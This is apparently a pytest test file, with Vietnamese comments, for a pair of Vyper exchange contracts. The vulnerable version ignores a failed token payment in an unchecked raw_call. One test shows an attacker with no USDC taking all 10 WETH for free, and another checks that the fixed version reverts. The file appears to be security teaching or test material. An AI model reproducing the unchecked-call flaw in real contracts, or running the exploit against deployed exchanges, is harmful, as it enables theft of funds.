"""
Cặp unchecked/Exchange (.vy): raw_call(revert_on_failure=False) bỏ qua kết quả.
Bối cảnh: quầy giữ 10 WETH, bán giá 2.000 USDC/WETH; attacker không có USDC.
Kịch bản: attacker gọi buy(10 WETH) mà không trả tiền.
  Vuln : attacker nhận 10 WETH, quầy không thu được USDC nào.
  Fixed: buy revert "payment failed".
"""
import boa
import pytest

from tests.conftest import E18, MAX_UINT, load_dev

GROUP, EXT = "unchecked", ".vy"
STOCK = 10 * E18


def setup_exchange(name, weth, usdc):
    ex = load_dev(GROUP, name + EXT, weth.address, usdc.address)
    weth.mint(ex.address, STOCK)
    return ex


@pytest.fixture(params=["Vuln_Exchange", "Fixed_Exchange"])
def exchange(request, weth, usdc):
    return setup_exchange(request.param, weth, usdc)


def test_normal_usage(exchange, weth, usdc, alice, deployer):
    """alice trả 4.000 USDC mua 2 WETH; owner rút được 4.000 USDC; người lạ không rút được."""
    usdc.mint(alice, 4_000 * E18)
    with boa.env.prank(alice):
        usdc.approve(exchange.address, MAX_UINT)
        exchange.buy(2 * E18)
        with boa.reverts("only owner"):
            exchange.collect()
    assert weth.balanceOf(alice) == 2 * E18 and usdc.balanceOf(alice) == 0
    exchange.collect()
    assert usdc.balanceOf(deployer) == 4_000 * E18


def test_exploit_vuln(weth, usdc, attacker):
    ex = setup_exchange("Vuln_Exchange", weth, usdc)
    with boa.env.prank(attacker):
        ex.buy(STOCK)
    assert weth.balanceOf(attacker) == STOCK and usdc.balanceOf(ex.address) == 0


def test_exploit_fixed(weth, usdc, attacker):
    ex = setup_exchange("Fixed_Exchange", weth, usdc)
    with boa.env.prank(attacker), boa.reverts("payment failed"):
        ex.buy(STOCK)
    assert weth.balanceOf(attacker) == 0
